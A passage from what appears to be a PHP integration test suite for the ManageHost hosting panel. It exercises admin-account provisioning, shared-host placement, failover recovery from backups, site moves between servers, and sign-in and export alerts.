        $logins->sync($jobs);
        assert_same(4, count($logins->status()[0]) , 'per-server status');

        // 3. On a server: the account, keys only, sudo, its keys.
        $users = [['name' => 'mhtadmin', 'keys' => [$key1, $key2]]];
        \ManageHost\Security\ServerLogins::apply($sys, $users);
        $pw = posix_getpwnam('mhtadmin');
        assert_true($pw !== false && $pw['shell'] === '/bin/bash');
        assert_true(in_array('mhtadmin', posix_getgrnam('mh-admins')['members'], true));
        $ak = $pw['dir'] . '/.ssh/authorized_keys';
        assert_same(2, substr_count((string) file_get_contents($ak), 'ssh-ed25519 '));
        assert_same('600', substr(sprintf('%o', fileperms($ak)), -3));
        assert_same((int) $pw['uid'], fileowner($ak));
        assert_true(str_contains((string) file_get_contents('/etc/sudoers.d/managehost-admins'), '%mh-admins ALL=(ALL:ALL) NOPASSWD: ALL'));
        assert_same(0, $sys->run(['visudo', '-cqf', '/etc/sudoers.d/managehost-admins'], false)[0]);
        $shadow = (string) shell_exec('getent shadow mhtadmin');
        assert_same('*', explode(':', $shadow)[1], 'no password, not locked');
        \ManageHost\Security\ServerLogins::apply($sys, [['name' => 'mhtadmin', 'keys' => [$key2]]]);
        assert_same(1, substr_count((string) file_get_contents($ak), 'ssh-ed25519 '), 'keys replaced');

        // 4. Removed: locked, keys gone, home kept. Added back: works again.
        \ManageHost\Security\ServerLogins::apply($sys, []);
        assert_same('', trim((string) preg_replace('/^#.*$/m', '', (string) file_get_contents($ak))));
        assert_true(!in_array('mhtadmin', posix_getgrnam('mh-admins')['members'] ?? [], true));
        assert_true(str_starts_with(explode(':', (string) shell_exec('getent shadow mhtadmin'))[1], '!'), 'locked');
        assert_true(is_dir($pw['dir']));
        \ManageHost\Security\ServerLogins::apply($sys, $users);
        assert_same('*', explode(':', (string) shell_exec('getent shadow mhtadmin'))[1]);
        assert_same('', explode(':', (string) shell_exec('getent shadow mhtadmin'))[7], 'no expiry');
        assert_same(2, substr_count((string) file_get_contents($ak), 'ssh-ed25519 '));

        // 5. An account ManageHost didn't make is left alone, and the server says so.
        $sys->run(['useradd', '--create-home', 'mhtother']);
        $e = assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => \ManageHost\Security\ServerLogins::apply($sys, [...$users, ['name' => 'mhtother', 'keys' => [$key1]]]));
        assert_true(str_contains($e->getMessage(), 'mhtother') && str_contains($e->getMessage(), 'left alone'), $e->getMessage());
        assert_true(!file_exists(posix_getpwnam('mhtother')['dir'] . '/.ssh/authorized_keys'));
        assert_true(in_array('mhtadmin', posix_getgrnam('mh-admins')['members'], true), 'the others carry on');
    } finally {
        $db->query("DELETE FROM jobs WHERE type = 'server.logins'");
        $db->query('UPDATE servers SET logins_hash = NULL');
        $cleanup();
    }
});

test('integration: shared hosting spreads new sites over the hosts with room, and grows at Katapult within its limit', function () {
    $db = Itest::$db;
    $saved = Config::all();
    $was = $db->all('SELECT id, shared_host FROM servers');
    $made = [];
    $db->query("DELETE FROM users WHERE email = 'host-test@example.test'");
    $customer = (int) $db->insert('users', ['name' => 'Host Test', 'email' => 'host-test@example.test', 'password_hash' => 'x', 'role' => 'customer', 'created_at' => gmdate('Y-m-d H:i:s')]);
    $siteIds = [];
    foreach (['a', 'b', 'c'] as $n) {
        $siteIds[] = (int) $db->insert('sites', ['user_id' => $customer, 'domain' => "host-{$n}.itest.example", 'php_version' => Itest::$php, 'status' => 'active', 'created_at' => gmdate('Y-m-d H:i:s')]);
    }
    $server = function (string $name, array $extra = []) use ($db, &$made): int {
        $id = (int) $db->insert('servers', $extra + ['name' => $name, 'role' => 'node', 'status' => 'active', 'shared_host' => 1,
            'disk_used_gb' => 10, 'disk_total_gb' => 100, 'mem_used_mb' => 1000, 'mem_total_mb' => 8000, 'created_at' => gmdate('Y-m-d H:i:s')]);
        $made[] = $id;
        return $id;
    };
    try {
        $db->query('UPDATE servers SET shared_host = 0');
        Config::set(Config::merge($saved, ['hosting' => ['sites_per_server' => 3, 'spare_sites' => 4, 'keep_for_bursts' => 1]]));
        $hosting = new \ManageHost\Services\SharedHosting($db);
        $a = $server('itest-host-a');
        $b = $server('itest-host-b');
        $full = $server('itest-host-disk', ['disk_used_gb' => 80]);
        $server('itest-own', ['user_id' => Itest::$bob['id']]); // someone's own server is never a shared host
        foreach ([$a, $a] as $i => $sid) {
            $db->insert('site_placements', ['site_id' => $siteIds[$i], 'server_id' => $sid, 'status' => 'active', 'created_at' => gmdate('Y-m-d H:i:s')]);
        }

        // Room: a has 1 left, b 3, the full disk none. New sites go to b.
        $hosts = array_column($hosting->hosts(), null, 'name');
        assert_same([1, 3, 0], [$hosts['itest-host-a']['room'], $hosts['itest-host-b']['room'], $hosts['itest-host-disk']['room']]);
        assert_same('disk 80% full', $hosts['itest-host-disk']['why']);
        assert_true(!isset($hosts['itest-own']), 'own server listed: ' . json_encode(array_keys($hosts)));
        assert_same($b, $hosting->pick());
        assert_same(4, $hosting->room());
        assert_same($b, (new \ManageHost\Services\Placements($db))->defaultServerFor($customer));
        assert_same((int) $db->scalar("SELECT id FROM servers WHERE user_id = ? AND name = 'itest-own'", [Itest::$bob['id']]), (new \ManageHost\Services\Placements($db))->defaultServerFor((int) Itest::$bob['id']), 'their own server first');

        // Enough room: nothing built.
        $asked = [];
        $req = function (string $reason, ?string &$why) use (&$asked): ?int { $asked[] = $reason; return 999; };
        assert_same('enough', $hosting->grow($req)['action']);
        // Short of room: one more host.
        $db->insert('site_placements', ['site_id' => $siteIds[2], 'server_id' => $b, 'status' => 'active', 'created_at' => gmdate('Y-m-d H:i:s')]);
        assert_same(3, $hosting->room());
        assert_same(['action' => 'building', 'server' => 999], $hosting->grow($req));
        assert_true(str_contains($asked[0], 'room for 3 more sites'), $asked[0]);
        assert_same('blocked', $hosting->grow(function (string $reason, ?string &$why): ?int { $why = 'the limit'; return null; })['action']);

        // Katapult: a host is named host-N, kept apart from autoscaling's allowance, and never stopped for being empty.
        Config::set(Config::merge(Config::all(), ['katapult' => ['enabled' => true, 'organization' => 'itest', 'data_center' => 'uk-lon-01', 'max_nodes' => 2]]));
        $cloud = new \ManageHost\Cloud\CloudNodes($db, Itest::$queue, new TestSystem());
        $live = $cloud->liveCount();
        assert_same(0, $live, 'no cloud servers in the test platform');
        $h1 = $cloud->request(null, 'test', $why, $how, true);
        assert_true($h1 !== null, (string) $why);
        $made[] = $h1;
        $row = $db->first('SELECT * FROM servers WHERE id = ?', [$h1]);
        assert_same(["host-{$h1}", 1, 'creating'], [$row['name'], (int) $row['shared_host'], $row['provider_state']]);
        assert_same('waiting', $hosting->grow($req)['action'], 'one host at a time');
        $db->update('servers', ['provider_state' => 'ready', 'status' => 'active', 'idle_since' => gmdate('Y-m-d H:i:s', time() - 86400)], 'id = ?', [$h1]);
        assert_same([], $cloud->reapIdle(), 'an empty host is kept for the next sites');
        $h2 = $cloud->request(null, 'test', $why, $how, true);
        if ($h2 !== null) {
            $made[] = $h2;
        }
        assert_true($h2 === null && str_contains((string) $why, '1 kept free for busy sites'), 'second host: ' . json_encode([$h2, $why]));
        $p = $cloud->request(null, 'busy site', $why);
        assert_true($p !== null, 'autoscaling can still use the last one');
        $made[] = $p;
        assert_same('pool-' . $p, $db->scalar('SELECT name FROM servers WHERE id = ?', [$p]));

        // The alert: short of room and nothing on its way.
        $db->update('servers', ['provider_state' => 'ready'], 'id = ?', [$p]);
        $db->update('servers', ['status' => 'pending'], 'id = ?', [$h1]);
        $alerts = array_values(array_filter((new \ManageHost\Alerts\Alerts($db))->conditions(time()), fn ($x) => $x['key'] === 'hosting.full'));
        assert_same(1, count($alerts));
        assert_true(str_contains($alerts[0]['subject'], 'room for 3 more sites') && str_contains((string) $alerts[0]['detail'], 'katapult.max_nodes = 2'), json_encode($alerts[0]));
        $grew = array_values(array_filter((new \ManageHost\Alerts\Alerts($db))->events(time()), fn ($x) => $x['key'] === "hosting.grow:{$h1}"));
        assert_same(1, count($grew));
    } finally {
        Config::set($saved);
        foreach ($made as $id) {
            $db->query("DELETE FROM jobs WHERE type LIKE 'cloud.%' AND JSON_EXTRACT(payload, '$.server_id') = CAST(? AS UNSIGNED)", [$id]);
            $db->query('DELETE FROM site_placements WHERE server_id = ?', [$id]);
            $db->query('DELETE FROM servers WHERE id = ?', [$id]);
        }
        foreach ($siteIds as $sid) {
            $db->query('DELETE FROM site_placements WHERE site_id = ?', [$sid]);
            $db->query('DELETE FROM sites WHERE id = ?', [$sid]);
        }
        $db->query("DELETE FROM users WHERE email = 'host-test@example.test'");
        foreach ($was as $w) {
            $db->update('servers', ['shared_host' => (int) $w['shared_host']], 'id = ?', [$w['id']]);
        }
    }
});

test('integration: when a server fails, its sites move to a spare with their database from the backup and shipped binary log, and it is fenced if it comes back', function () {
    if (!getenv('MH_TEST_S3')) {
        echo "    (skipped: set MH_TEST_S3)\n";
        return;
    }
    $db = Itest::$db;
    $saved = Config::all();
    [$nodeDb, $agent] = itest_agent();
    $db->update('servers', ['status' => 'active', 'last_seen_at' => gmdate('Y-m-d H:i:s')], 'id = 2');
    $system = new \ManageHost\Provisioning\System();
    // Server 2 holds no storage credentials: its backups go through the control server's broker.
    $broker = new \ManageHost\Backup\BackupBroker($db, \ManageHost\Backup\S3Client::fromConfig(Config::get('backups.s3')), 5 * 1024 * 1024);
    $store = fn () => new \ManageHost\Backup\BrokeredStore($nodeDb, fn () => $broker->runOnce(), 10);
    $nodeBackups = fn () => new \ManageHost\Backup\BackupManager($nodeDb, $system, $store(), null);
    $recovery = fn () => new \ManageHost\Provisioning\Recovery($db, Itest::$queue, new TestSystem(), Itest::$cf->client(), fn (string $ip) => false);
    /** Control and server 1 only: server 2 is down. */
    $controlWork = function () use ($db): void {
        for ($round = 0; $round < 80; $round++) {
            $db->query("UPDATE jobs SET run_after = NULL WHERE status = 'queued' AND (server_id IS NULL OR server_id = 1)");
            $did = false;
            while ($job = Itest::$worker->claim()) {
                ob_start(); Itest::$worker->process($job); ob_end_clean(); $did = true;
            }
            if (!$did) {
                return;
            }
        }
        throw new TestFailure('recovery jobs did not settle');
    };

    // A site on server 2 only, with its database there, no git: its public folder is only in backups.
    $siteId = Itest::sites()->create(Itest::$alice, 'recover-me.test', Itest::$php, false, (int) Itest::$admin['id'], 'website', [2]);
    itest_cluster_work($agent);
    [$dbId, $name, $user] = (new DatabaseService($db, Itest::$queue))->create(Itest::$alice, 'rec', $siteId, (int) Itest::$admin['id']);
    itest_cluster_work($agent);
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$siteId]);
    assert_same(['active', 2], [$site['status'], (int) $db->scalar('SELECT server_id FROM `databases` WHERE id = ?', [$dbId])]);
    $home = "/srv/mh-test/sites/{$site['system_user']}";
    $admin = new PDO("mysql:unix_socket=/var/run/mysqld/mysqld.sock;dbname={$name}", 'root', '', [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION]);
    $pitr = fn () => new \ManageHost\Backup\PointInTime($nodeDb, $system, $store(), $nodeBackups());
    @unlink(\ManageHost\Provisioning\Paths::backups() . '/binlog-state.json');

    try {
        // Server 2's backups: the binary log is followed, a full backup, then changes shipped, then changes that weren't.
        itest_as_node2(fn () => $pitr()->ship(2));
        $admin->exec('DROP TABLE IF EXISTS orders');
        $admin->exec('CREATE TABLE orders (id INT AUTO_INCREMENT PRIMARY KEY, note VARCHAR(40))');
        $admin->exec("INSERT INTO orders (note) VALUES ('in the backup')");
        file_put_contents("{$home}/public/page.html", 'from the backup');
        (new \ManageHost\Backup\BackupKeys($db))->sync(); // the account's key reaches server 2, as the control worker does each minute
        $base = itest_as_node2(fn () => $nodeBackups()->backupSite($siteId, 'manual', 'full'));
        $broker->runOnce(); // verified in storage
        assert_same(2, (int) $db->scalar('SELECT server_id FROM backups WHERE id = ?', [$base]));
        $admin->exec("INSERT INTO orders (note) VALUES ('shipped after')");
        assert_same(1, itest_as_node2(fn () => $pitr()->ship(2)), 'a segment from server 2');
        $broker->runOnce();
        $admin->exec("INSERT INTO orders (note) VALUES ('never shipped')");

        // Server 2 stops answering. Not yet: under the delay, or while it still answers on the network.
        $db->update('servers', ['status' => 'offline', 'last_seen_at' => gmdate('Y-m-d H:i:s', time() - 4 * 60)], 'id = 2');
        Config::set(Config::merge($saved, ['recovery' => ['after_minutes' => 10, 'probe_ports' => []]]));
        assert_same(0, $recovery()->scan(), 'within the delay');
        $db->update('servers', ['last_seen_at' => gmdate('Y-m-d H:i:s', time() - 11 * 60)], 'id = 2');
        $db->insert('patch_runs', ['server_id' => 2, 'mode' => 'security', 'status' => 'waiting', 'started_at' => gmdate('Y-m-d H:i:s')]);
        assert_same(0, $recovery()->scan(), 'a server rebooting for patches is left alone');
        $db->query('DELETE FROM patch_runs WHERE server_id = 2');

        $onTwo = $recovery()->sitesOn(2);
        assert_true(in_array($siteId, $onTwo, true), json_encode($onTwo));
        $held = new \ManageHost\Provisioning\Recovery($db, Itest::$queue, new TestSystem(), Itest::$cf->client(), fn (string $ip) => true);
        assert_same(count($onTwo), $held->scan());
        $rec = (int) $db->scalar('SELECT id FROM site_recoveries WHERE site_id = ? ORDER BY id DESC', [$siteId]);
        assert_throws(\ManageHost\Provisioning\DeferJob::class, fn () => $held->step($rec));
        assert_same('held', $db->scalar('SELECT state FROM site_recoveries WHERE id = ?', [$rec]), 'up but not reporting: nothing moves');
        assert_same(0, $held->scan(), 'one recovery per site');

        // Silent on the network too: every site on server 2 is recovered.
        $controlWork();
        $recs = $db->all('SELECT r.*, x.domain FROM site_recoveries r JOIN sites x ON x.id = r.site_id ORDER BY r.id');
        foreach ($recs as $r) {
            assert_same('done', $r['state'], "{$r['domain']}: {$r['message']}");
        }
        $r = $db->first('SELECT * FROM site_recoveries WHERE id = ?', [$rec]);
        assert_same(1, (int) $r['to_server_id']);
        assert_true(str_contains((string) $r['message'], 'is back, on control instead of web2'), $r['message']);

        // The site serves from server 1 only, with its files and database as at the last shipped segment.
        $placements = $db->all('SELECT server_id, status, in_rotation, rotation_hold FROM site_placements WHERE site_id = ? ORDER BY server_id', [$siteId]);
        assert_same([[1, 'active', 1, null], [2, 'removing', 0, 'server_down']], array_map(fn ($p) => [(int) $p['server_id'], $p['status'], (int) $p['in_rotation'], $p['rotation_hold']], $placements));
        $zone = $db->first('SELECT * FROM zones WHERE id = ?', [$site['zone_id']]);
        $a = array_values(array_map(fn ($x) => $x['content'], array_filter(Itest::$cf->records[$zone['cf_zone_id']], fn ($x) => $x['name'] === 'recover-me.test' && $x['type'] === 'A')));
        assert_same(['192.0.2.10'], $a);
        assert_same('from the backup', (string) @file_get_contents("{$home}/public/page.html"));
        $d = $db->first('SELECT * FROM `databases` WHERE id = ?', [$dbId]);
        assert_same([1, 'active'], [(int) $d['server_id'], $d['status']]);
        $rows = $admin->query('SELECT note FROM orders ORDER BY id')->fetchAll(PDO::FETCH_COLUMN);
        assert_same(['in the backup', 'shipped after'], $rows, 'up to the last shipped segment');
        $job = $db->first("SELECT * FROM jobs WHERE type = 'database.recover' AND database_id = ? ORDER BY id DESC", [$dbId]);
        assert_true(str_contains((string) $job['log'], "on top of backup #{$base}") && !str_contains((string) $job['payload'], '"password":"'), (string) $job['log']);
        $data = json_decode((string) $r['data'], true);
        assert_same([(string) $dbId => true], $data['databases'], 'the new password is not kept');
        // A site served elsewhere too just leaves server 2's rotation.
        $ha = (int) $db->scalar("SELECT id FROM sites WHERE domain = 'bob-ha.test'");
        assert_same(1, (int) $db->scalar('SELECT to_server_id FROM site_recoveries WHERE site_id = ?', [$ha]));
        assert_same(0, (int) $db->scalar('SELECT in_rotation FROM site_placements WHERE site_id = ? AND server_id = 2', [$ha]));
        $alerts = array_column((new \ManageHost\Alerts\Alerts($db))->events(time()), 'key');
        assert_true(in_array("recovery.done:{$rec}", $alerts, true), json_encode($alerts));

        // Server 2 comes back: the sites moved off it are uninstalled there, once.
        $db->update('servers', ['status' => 'active', 'last_seen_at' => gmdate('Y-m-d H:i:s')], 'id = 2');
        $fenced = $recovery()->fence();
        assert_same(count($onTwo), $fenced);
        assert_same(0, $recovery()->fence(), 'not again while queued');
        assert_true((bool) $db->scalar("SELECT 1 FROM jobs WHERE type = 'site.uninstall' AND site_id = ? AND server_id = 2 AND status = 'queued'", [$siteId]));
        assert_same(0, $recovery()->scan(), 'nothing failed now');
    } finally {
        Config::set($saved);
        // (The uninstalls aren't run: server 2 shares this machine with server 1.)
        $db->query("DELETE FROM jobs WHERE status = 'queued' AND server_id = 2");
        $db->query('DELETE FROM patch_runs WHERE server_id = 2');
        $db->query("DELETE FROM site_placements WHERE server_id = 2 AND rotation_hold = 'server_down' AND site_id = ?", [$siteId]);
        $db->query("UPDATE site_placements SET status = 'active', in_rotation = 1, rotation_hold = NULL WHERE server_id = 2 AND rotation_hold = 'server_down'");
        $db->update('servers', ['status' => 'active', 'last_seen_at' => gmdate('Y-m-d H:i:s')], 'id = 2');
    }
});

test('integration: a site moves off the control server onto a node with its databases: read-only before the copy, switched, then removed, and undone when it stops before the switch', function () {
    $db = Itest::$db;
    $saved = Config::all();
    $db->update('servers', ['status' => 'active', 'last_seen_at' => gmdate('Y-m-d H:i:s')], 'id = 2');
    $move = fn () => new \ManageHost\Provisioning\SiteMove($db, Itest::$queue, new TestSystem(), Itest::$cf->client());
    $controlWork = function () use ($db): void {
        for ($round = 0; $round < 40; $round++) {
            $db->query("UPDATE jobs SET run_after = NULL WHERE status = 'queued' AND (server_id IS NULL OR server_id = 1)");
            $did = false;
            while ($job = Itest::$worker->claim()) {
                ob_start(); Itest::$worker->process($job); ob_end_clean(); $did = true;
            }
            if (!$did) {
                return;
            }
        }
    };
    $siteId = Itest::sites()->create(Itest::$alice, 'move-me.test', Itest::$php, false, (int) Itest::$admin['id'], 'website', [1]);
    $controlWork();
    [$dbId] = (new DatabaseService($db, Itest::$queue))->create(Itest::$alice, 'mv', $siteId, (int) Itest::$admin['id']);
    $controlWork();
    assert_same(['active', 'active'], [$db->scalar('SELECT status FROM sites WHERE id = ?', [$siteId]), $db->scalar('SELECT status FROM `databases` WHERE id = ?', [$dbId])]);
    $db->query("UPDATE jobs SET status = 'done' WHERE status = 'queued' AND server_id = 2");
    $site = fn () => $db->first('SELECT * FROM sites WHERE id = ?', [$siteId]);
    /** One step of the move; the jobs it asked for finish as $finish says (the nodes' side is faked). */
    $step = function (int $id, ?callable $finish = null) use ($move, $db): string {
        try {
            $move()->step($id);
        } catch (\ManageHost\Provisioning\DeferJob) {
        }
        if ($finish !== null) {
            $finish();
        }
        return (string) $db->scalar('SELECT state FROM site_moves WHERE id = ?', [$id]);
    };
    $done = fn (string $type) => $db->query("UPDATE jobs SET status = 'done' WHERE type = ? AND status = 'queued'", [$type]);
    try {
        // Refused: backups off, the server it's on, a server that isn't there.
        Config::set(Config::merge($saved, ['backups' => ['enabled' => false]]));
        assert_true(str_contains((string) $move()->refusal($site(), 2), 'Backups are off'), (string) $move()->refusal($site(), 2));
        Config::set(Config::merge($saved, ['backups' => ['enabled' => true]]));
        assert_true(str_contains((string) $move()->refusal($site(), 1), 'already on'), (string) $move()->refusal($site(), 1));
        assert_true(str_contains((string) $move()->refusal($site(), 999), 'not an active web server'), (string) $move()->refusal($site(), 999));
        assert_same(null, $move()->refusal($site(), 2));

        // Started: installed on server 2 out of rotation; control serves as before.
        $id = $move()->start($siteId, 2, (int) Itest::$admin['id']);
        assert_true(str_contains((string) $move()->refusal($site(), 2), 'already moving'), (string) $move()->refusal($site(), 2));
        assert_same('installing', $step($id));
        $p = $db->first('SELECT * FROM site_placements WHERE site_id = ? AND server_id = 2', [$siteId]);
        assert_same([0, 'warming'], [(int) $p['in_rotation'], $p['rotation_hold']]);
        assert_same(1, (new \ManageHost\Services\Placements($db))->primaryServerId($siteId), 'control is still first');
        $db->update('site_placements', ['status' => 'active'], 'id = ?', [$p['id']]);

        // The copy: its database is made read-only on control before the backup is asked for.
        assert_same('copying', $step($id));
        assert_same(1, (int) $db->scalar('SELECT frozen FROM `databases` WHERE id = ?', [$dbId]));
        assert_true((bool) $db->scalar("SELECT 1 FROM jobs WHERE type = 'database.grants' AND database_id = ? AND server_id = 1 AND status = 'queued'", [$dbId]));
        assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE type = 'site.backup' AND site_id = ? AND status = 'queued'", [$siteId]), 'no backup before it is read-only');
        $done('database.grants');
        assert_same('copying', $step($id));
        assert_true((bool) $db->scalar("SELECT 1 FROM jobs WHERE type = 'site.backup' AND site_id = ? AND server_id = 1 AND status = 'queued'", [$siteId]));
        $done('site.backup');
        assert_same('copying', $step($id), 'waits for the backup to be verified');
        $now = gmdate('Y-m-d H:i:s');
        $backup = (int) $db->insert('backups', ['kind' => 'site', 'site_id' => $siteId, 'server_id' => 1, 'scope' => 'full', 'label' => 'move-me.test', 'status' => 'done', 'trigger_type' => 'manual', 'started_at' => $now, 'finished_at' => $now, 'verified_at' => $now]);

        // Files, then the database, onto server 2 from that backup.
        assert_same('files', $step($id));
        assert_true((bool) $db->scalar("SELECT 1 FROM jobs WHERE type = 'site.recover_files' AND site_id = ? AND server_id = 2 AND status = 'queued'", [$siteId]));
        $done('site.recover_files');
        assert_same('databases', $step($id));
        $recover = $db->first("SELECT * FROM jobs WHERE type = 'database.recover' AND database_id = ? AND server_id = 2 ORDER BY id DESC", [$dbId]);
        assert_true($recover !== null && !str_contains((string) $recover['payload'], '"password":"'), 'the password is sealed in the job');
        $d = $db->first('SELECT * FROM `databases` WHERE id = ?', [$dbId]);
        assert_same([1, 1], [(int) $d['server_id'], (int) $d['frozen']], 'still on control, read-only, until the switch');
        $done('database.recover');

        // The switch: server 2 is first, holds the database with its rights, serves; control is drained and removed.
        assert_same('done', $step($id));
        $m = $db->first('SELECT * FROM site_moves WHERE id = ?', [$id]);
        assert_true(str_contains((string) $m['message'], 'moved from control to web2'), (string) $m['message']);
        assert_same(2, (new \ManageHost\Services\Placements($db))->primaryServerId($siteId));
        $d = $db->first('SELECT * FROM `databases` WHERE id = ?', [$dbId]);
        assert_same([2, 'active', 0], [(int) $d['server_id'], $d['status'], (int) $d['frozen']]);
        assert_true((bool) $db->scalar("SELECT 1 FROM jobs WHERE type = 'database.grants' AND database_id = ? AND server_id = 2 AND status = 'queued'", [$dbId]));
        $placements = $db->all('SELECT server_id, status, in_rotation FROM site_placements WHERE site_id = ? ORDER BY server_id', [$siteId]);
        assert_same([[1, 'removing', 0], [2, 'active', 1]], array_map(fn ($p) => [(int) $p['server_id'], $p['status'], (int) $p['in_rotation']], $placements));
        assert_true((bool) $db->scalar("SELECT 1 FROM jobs WHERE type = 'site.uninstall' AND site_id = ? AND server_id = 1", [$siteId]));
        $drop = $db->first("SELECT * FROM jobs WHERE type = 'database.drop_copy' AND database_id = ? AND server_id = 1", [$dbId]);
        assert_true($drop !== null && strtotime($drop['run_after'] . ' UTC') > time() + 23 * 3600, 'the old copy stays a day');
        assert_same([(string) $dbId => true], json_decode((string) $m['data'], true)['databases'], 'the new password is not kept');
        $zone = $db->first('SELECT * FROM zones WHERE id = ?', [$site()['zone_id']]);
        $a = array_values(array_map(fn ($x) => $x['content'], array_filter(Itest::$cf->records[$zone['cf_zone_id']] ?? [], fn ($x) => $x['name'] === 'move-me.test' && $x['type'] === 'A')));
        assert_true(!in_array('192.0.2.10', $a, true), 'control out of DNS: ' . json_encode($a));
        $db->query("DELETE FROM site_placements WHERE site_id = ? AND server_id = 1", [$siteId]);

        // Back to control, cancelled after the copy began: the database is writable on server 2 again, the site comes off control.
        $db->query("UPDATE jobs SET status = 'done' WHERE site_id = ? AND status = 'queued'", [$siteId]);
        $back = $move()->start($siteId, 1, null);
        $step($back);
        $db->update('site_placements', ['status' => 'active'], 'site_id = ? AND server_id = 1', [$siteId]);
        assert_same('copying', $step($back));
        assert_same(1, (int) $db->scalar('SELECT frozen FROM `databases` WHERE id = ?', [$dbId]));
        $move()->cancel($back, null);
        assert_same('cancelled', $db->scalar('SELECT state FROM site_moves WHERE id = ?', [$back]));
        $d = $db->first('SELECT * FROM `databases` WHERE id = ?', [$dbId]);
        assert_same([2, 'active', 0], [(int) $d['server_id'], $d['status'], (int) $d['frozen']]);
        assert_true((bool) $db->scalar("SELECT 1 FROM jobs WHERE type = 'database.grants' AND database_id = ? AND server_id = 2 AND status = 'queued'", [$dbId]), 'its rights back on server 2');
        assert_same('removing', $db->scalar('SELECT status FROM site_placements WHERE site_id = ? AND server_id = 1', [$siteId]));
        assert_same(2, (new \ManageHost\Services\Placements($db))->primaryServerId($siteId));
        assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => $move()->cancel($back, null));
        assert_true($backup > 0);

        // The site's page: what happened, and the move form (one server again).
        $db->query("DELETE FROM site_placements WHERE site_id = ? AND server_id = 1", [$siteId]);
        $db->query("UPDATE jobs SET status = 'done' WHERE site_id = ? AND status = 'queued'", [$siteId]);
        $_SESSION = [];
        \ManageHost\Core\Auth::login($db->first('SELECT * FROM users WHERE id = ?', [(int) Itest::$admin['id']]), false);
        $req = new \ManageHost\Core\Request('GET', "/sites/{$siteId}");
        $req->params = ['id' => (string) $siteId];
        $page = (new \ManageHost\Controllers\SiteController())->show($req)->body;
        assert_true(str_contains($page, 'Move cancelled') && str_contains($page, 'Move to server') && str_contains($page, 'action="/sites/' . $siteId . '/move"'), 'site page shows the move');
    } finally {
        Config::set($saved);
        // Gone again, so the account's site limit is as the later tests expect.
        $db->query("UPDATE jobs SET status = 'done' WHERE site_id = ? AND status = 'queued'", [$siteId]);
        $db->query('DELETE FROM `databases` WHERE site_id = ?', [$siteId]);
        $db->query('DELETE FROM sites WHERE id = ?', [$siteId]);
    }
});

test('integration: new browsers and countries email the person, risky account changes alert the team, exports tell the customer', function () {
    $db = Itest::$db;
    $saved = Config::all();
    Config::set(Config::merge($saved, [
        'alerts' => ['from' => 'alerts@wildye.test'],
        'mail' => ['ghostparse' => ['api_key' => 'ek_live_test']],
        'app' => ['name' => 'WILDYE', 'url' => 'https://panel.wildye.test'],
        'data_browser' => ['export_alert_per_day' => 2],
    ]));
    $now = gmdate('Y-m-d H:i:s');
    $admin = $db->insert('users', ['name' => 'Watch Admin', 'email' => 'watch-admin@wildye.test', 'password_hash' => \ManageHost\Core\Auth::hash('a long admin password 1'), 'role' => 'admin', 'created_at' => $now]);
    $cust = $db->insert('users', ['name' => 'Jo Owner', 'company' => 'Watch Co', 'email' => 'jo@watch.test', 'password_hash' => 'x', 'role' => 'customer', 'portal_access' => 1, 'created_at' => $now]);
    $quiet = $db->insert('users', ['name' => 'No Login', 'email' => 'nologin@watch.test', 'password_hash' => '!x', 'role' => 'customer', 'portal_access' => 0, 'created_at' => $now]);
    $cookies = [];
    \ManageHost\Security\SignIns::$setCookie = function (string $token) use (&$cookies): void {
        $cookies[] = $token;
    };
    $mail = new FakeGhostParse();
    try {
        $db->query('DELETE FROM security_events WHERE kind IN (\'admin_sign_in\', \'account_change\', \'export_volume\', \'unusual_address\')');
        $signIns = new \ManageHost\Security\SignIns($db);
        $user = $db->first('SELECT * FROM users WHERE id = ?', [$admin]);
        $iphone = ['HTTP_USER_AGENT' => 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Version/18.1 Mobile/15E148 Safari/604.1', 'HTTP_CF_IPCOUNTRY' => 'GB'];

        // The first sign-in after the update only learns the browser: no email for the one they always use.
        $r = $signIns->record($user, 'passkey', '81.2.69.5', $iphone, []);
        assert_same(true, $r['first']);
        assert_same(1, count($cookies), 'the browser gets its cookie');
        assert_same(0, (int) $db->scalar('SELECT COUNT(*) FROM account_notices WHERE user_id = ?', [$admin]));
        // Same browser again: nothing.
        $r = $signIns->record($user, 'passkey', '81.2.69.9', $iphone, [\ManageHost\Security\SignIns::COOKIE => $cookies[0]]);
        assert_same([false, false], [$r['new_device'], $r['new_country']]);
        assert_same('81.2.69.9', $db->scalar('SELECT last_ip FROM user_devices WHERE user_id = ?', [$admin]));
        // A new browser in the same country: an email, no security event.
        $r = $signIns->record($user, 'password and authenticator code', '81.2.69.20', ['HTTP_USER_AGENT' => 'Mozilla/5.0 (Windows NT 10.0) Chrome/131.0.0.0 Safari/537.36', 'HTTP_CF_IPCOUNTRY' => 'GB'], []);
        assert_same([true, false], [$r['new_device'], $r['new_country']]);
        $n = $db->first('SELECT * FROM account_notices WHERE user_id = ? ORDER BY id DESC', [$admin]);
        assert_same('sign_in_device', $n['kind']);
        assert_true(str_contains($n['body'], 'Chrome on Windows') && str_contains($n['body'], '81.2.69.20'));
        assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM security_events WHERE kind = 'admin_sign_in'"));
        // Known browser, new country: an email, and for an administrator a security event.
        $r = $signIns->record($user, 'passkey', '5.9.1.1', ['HTTP_CF_IPCOUNTRY' => 'DE'] + $iphone, [\ManageHost\Security\SignIns::COOKIE => $cookies[0]]);
        assert_same([false, true], [$r['new_device'], $r['new_country']]);
        assert_same('sign_in_country', $db->scalar('SELECT kind FROM account_notices WHERE user_id = ? ORDER BY id DESC LIMIT 1', [$admin]));
        $ev = $db->first("SELECT * FROM security_events WHERE kind = 'admin_sign_in' ORDER BY id DESC");
        assert_true($ev !== null && str_contains($ev['summary'], 'watch-admin@wildye.test') && $ev['severity'] === 'warning');
        // Customers get the email but aren't a security event.
        $custRow = $db->first('SELECT * FROM users WHERE id = ?', [$cust]);
        $signIns->record($custRow, 'password', '81.2.69.5', $iphone, []);
        $signIns->record($custRow, 'password', '9.9.9.9', ['HTTP_CF_IPCOUNTRY' => 'US'] + $iphone, []);
        assert_same(1, (int) $db->scalar("SELECT COUNT(*) FROM security_events WHERE kind = 'admin_sign_in'"));
